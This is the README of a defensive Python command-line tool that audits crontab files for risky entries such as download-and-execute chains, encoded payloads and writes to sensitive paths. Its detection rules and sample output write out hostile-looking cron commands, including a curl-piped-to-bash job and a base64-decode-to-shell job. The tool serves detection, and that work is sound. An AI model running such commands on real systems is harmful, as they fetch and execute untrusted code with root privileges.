# cron-audit

`cron-audit` is an offline Python CLI that audits crontab files. It highlights
download-and-execute chains, encoded payloads, writes to sensitive paths,
untrusted environment settings, scripts run from temp directories, every-minute
jobs, reboot jobs, and root schedules. Version **0.1.0**.

It reads local files only. It never installs cron jobs, runs commands, or
contacts the network.

## Input formats

- **User crontab (default):** five schedule fields, then the command. Lines
  starting with `@reboot`, `@daily`, and similar special schedules are
  accepted.
- **System crontab (`--system`):** five schedule fields, a user field, then the
  command. Files such as `/etc/crontab` and `/etc/cron.d/*` use this format.

Environment assignments such as `PATH=/usr/bin` are parsed. Full-line comments
and blank lines are ignored. Other malformed lines are counted.

## Checks

- **high – `download_and_execute`:** the command uses `curl` or `wget` and
  pipes output to a shell.
- **high – `encoded_payload`:** the command uses `base64 -d`, `base64 --decode`,
  `xxd -r`, or `eval`.
- **high – `sensitive_path_write`:** the command references `/etc/cron*`,
  `/etc/sudoers`, `/etc/passwd`, `/etc/shadow`, `/etc/ld.so.preload`,
  `authorized_keys`, or `/root/.ssh`, and also contains a write or permission
  marker such as `>`, `tee`, `sed -i`, `cp`, `mv`, `chmod`, or `chown`.
- **high – `untrusted_env`:** `PATH` or `PYTHONPATH` includes `/tmp`,
  `/var/tmp`, or `/dev/shm`, or non-empty `LD_PRELOAD` or `BASH_ENV` is set.
- **high – `temp_script_execution`:** the command runs a path under `/tmp`,
  `/var/tmp`, or `/dev/shm`, directly or through a shell, Python, or Perl.
- **medium – `every_minute`:** the schedule is `* * * * *`.
- **low – `reboot_entry`:** the schedule is `@reboot`.
- **low – `root_schedule`:** in system format, the user is `root`.

Findings are grouped per rule. Each finding has a count and up to three
examples with source lines.

## Install

Python 3.10 or newer is required. There are no runtime dependencies.

```bash
python -m pip install .
```

For development:

```bash
python -m pip install -e ".[dev]"
```

## Usage

```bash
cron-audit alice.cron
cron-audit /etc/crontab --system
cron-audit alice.cron --json
cron-audit alice.cron --min-severity high
cron-audit alice.cron --fail-on-findings
python -m cron_audit alice.cron
```

Options:

| Option | Meaning |
| --- | --- |
| `--system` | Parse input in system crontab format with a user field |
| `--json` | Print a machine-readable JSON report |
| `--min-severity {low,medium,high}` | Only report findings at or above this severity (default: `low`) |
| `--fail-on-findings` | Exit with status 1 when at least one finding is reported |
| `--version` | Print the version |

Exit codes: `0` for a completed scan, `1` when `--fail-on-findings` is set and
findings remain, `2` when no input file could be read. Unreadable files produce
warnings on stderr and entries in `errors`.

### Real output example

Input `crontab` was a system-format file with a `PATH` pointing to `/tmp`, a
`curl | bash` job for root, a `base64 -d | sh` job for root, a normal backup
job, an every-minute check job, and a root `@reboot` job.

Command:

```bash
cron-audit crontab --system
```

Real output:

```text
Scanned 1 file(s): 5 entry(ies), 1 env variable(s), 0 malformed line(s).
Findings (6):
  [HIGH] download_and_execute (1): command downloads content and pipes it to a shell examples=line 2: */5 * * * * root curl -fsSL https://example.test/x.sh | bash
  [HIGH] encoded_payload (1): command decodes or evaluates inline content examples=line 3: 0 3 * * * root echo aGk= | base64 -d | sh
  [HIGH] untrusted_env (1): cron environment changes loader, shell startup or temp PATH examples=line 1: PATH=/tmp/bin:/usr/bin
  [MEDIUM] every_minute (1): job runs every minute examples=line 5: * * * * * backup /usr/local/bin/check.sh
  [LOW] reboot_entry (1): job runs at every boot examples=line 6: @reboot root /usr/local/bin/start
  [LOW] root_schedule (3): system cron job runs as root examples=line 2: */5 * * * * root curl -fsSL https://example.test/x.sh | bash | line 3: 0 3 * * * root echo aGk= | base64 -d | sh | line 6: @reboot root /usr/local/bin/start
```

With `--json`, the report contains `summary`, `findings`, and `errors`. Each
finding has `rule`, `severity`, `count`, `examples`, and `message`.

## Tests and CI

```bash
ruff check .
ruff format --check .
mypy src
pytest --cov=cron_audit --cov-branch --cov-fail-under=85
```

These checks run on Python 3.10, 3.11, and 3.12. A `v*` tag runs the release
workflow, checks the tag against `pyproject.toml`, builds the wheel and source
distribution, and uploads both to a GitHub release.

## Honest limits

- Patterns are heuristic and can flag legitimate jobs. Legitimate scripts may
  also use pipes, `eval`, `/tmp`, or writes to `/etc/cron.d`. Review examples
  before you change a job.
- Commands are matched as text. The tool does not expand variables, aliases,
  shell wrappers, `$(...)`, or scripts called by the job. It does not inspect
  the target script.
- Only common shell pipelines (`curl` or `wget` to a shell) are detected. Other
  download tools, split commands, and obfuscated pipelines are not covered.
- The parser does not support time zone suffixes, `CRON_TZ`, `~` user paths, or
  `%` input redirection semantics. User crontab format and system crontab
  format must be selected correctly with `--system`.
- `Include` directives and `/etc/cron.d` drop-in discovery are not performed.
  You must pass each file explicitly.
- File permissions and ownership are not checked. A world-writable cron file is
  not reported.
- There is no time window, baseline, allowlist, or risk score. Each matching
  rule is reported independently.
